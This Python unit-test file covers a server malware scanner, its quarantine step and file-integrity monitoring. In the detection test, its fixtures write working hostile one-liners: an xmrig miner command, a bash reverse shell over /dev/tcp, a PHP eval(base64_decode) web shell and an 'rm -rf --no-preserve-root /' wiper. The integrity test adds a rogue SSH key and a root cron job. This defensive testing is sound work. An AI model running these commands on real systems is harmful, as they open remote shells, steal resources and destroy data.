"""Unit tests for expert malware/sabotage scanner, FIM baseline, and auto-quarantine."""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from server_setup.cli import main as cli_main
from server_setup.security_guard import (
    create_fim_baseline,
    scan_directory,
    verify_fim_baseline,
)


class SecurityGuardTests(unittest.TestCase):
    def test_clean_directory_passes_with_zero_false_positives(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "app.py").write_text("print('Hello SBA private server')\n", encoding="utf-8")
            (root / "run.sh").write_text("#!/usr/bin/env bash\necho 'healthy'\n", encoding="utf-8")
            report = scan_directory(root, use_clamav=False)
            self.assertTrue(report.passed)
            self.assertEqual(report.files_scanned, 2)
            self.assertEqual(report.findings, [])

    def test_detects_cryptominer_revshell_webshell_sabotage_and_quarantines(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "opt"
            qdir = Path(tmp) / "quarantine"
            root.mkdir()
            (root / "miner.sh").write_text("#!/bin/sh\nxmrig -o stratum+tcp://pool.supportxmr.com:3333\n", encoding="utf-8")
            (root / "shell.sh").write_text("bash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n", encoding="utf-8")
            (root / "backdoor.php").write_text("<?php eval(base64_decode($_POST['x'])); ?>\n", encoding="utf-8")
            (root / "wiper.sh").write_text("rm -rf --no-preserve-root /\n", encoding="utf-8")

            report = scan_directory(root, use_clamav=False, quarantine_dir=qdir)
            self.assertFalse(report.passed)
            rule_ids = {f.rule_id for f in report.findings}
            self.assertIn("MAL-MINER-001", rule_ids)
            self.assertIn("MAL-REVSHELL-001", rule_ids)
            self.assertIn("MAL-WEBSHELL-001", rule_ids)
            self.assertIn("MAL-SABOTAGE-001", rule_ids)
            self.assertEqual(len(report.quarantined), 4)
            # Original malicious files must be removed from target directory
            self.assertEqual(list(root.iterdir()), [])
            # Forensic JSON manifests must exist in quarantine dir
            manifests = list(qdir.glob("*.json"))
            self.assertEqual(len(manifests), 4)
            meta = json.loads(manifests[0].read_text(encoding="utf-8"))
            self.assertIn("sha256", meta)
            self.assertIn("reasons", meta)

    def test_flags_elf_binary_in_temp_directory(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "dropped_bin").write_bytes(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 32)
            report = scan_directory(root, use_clamav=False, flag_temp_elf=True)
            self.assertFalse(report.passed)
            self.assertTrue(any(f.rule_id == "MAL-TEMP-ELF" for f in report.findings))

    def test_fim_detects_tampering_added_and_deleted_files(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            monitored = Path(tmp) / "etc_sim"
            monitored.mkdir()
            f1 = monitored / "authorized_keys"
            f2 = monitored / "sshd_config"
            f1.write_text("ssh-ed25519 AAAAC3Nza owner@sba\n", encoding="utf-8")
            f2.write_text("PermitRootLogin no\n", encoding="utf-8")
            baseline = Path(tmp) / "fim.json"

            create_fim_baseline([monitored], baseline)
            ok = verify_fim_baseline(baseline)
            self.assertTrue(ok["passed"])

            # Simulate deliberate insider tampering: inject rogue SSH key, delete config, drop backdoor
            f1.write_text("ssh-ed25519 AAAAC3Nza owner@sba\nssh-ed25519 AAAA_ROGUE attacker@x\n", encoding="utf-8")
            f2.unlink()
            (monitored / "rogue.cron").write_text("* * * * * root /tmp/x\n", encoding="utf-8")

            bad = verify_fim_baseline(baseline)
            self.assertFalse(bad["passed"])
            self.assertEqual(len(bad["modified"]), 1)
            self.assertEqual(len(bad["deleted"]), 1)
            self.assertEqual(len(bad["added"]), 1)

    def test_cli_guard_scan_and_fim_exit_codes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            (root / "ok.txt").write_text("normal config\n", encoding="utf-8")
            baseline = Path(tmp) / "fim.json"

            self.assertEqual(cli_main(["guard", "scan", "--dir", str(root), "--no-clamav"]), 0)
            self.assertEqual(cli_main(["guard", "fim-init", "--baseline", str(baseline), "--paths", str(root)]), 0)
            self.assertEqual(cli_main(["guard", "fim-verify", "--baseline", str(baseline)]), 0)


if __name__ == "__main__":
    unittest.main()
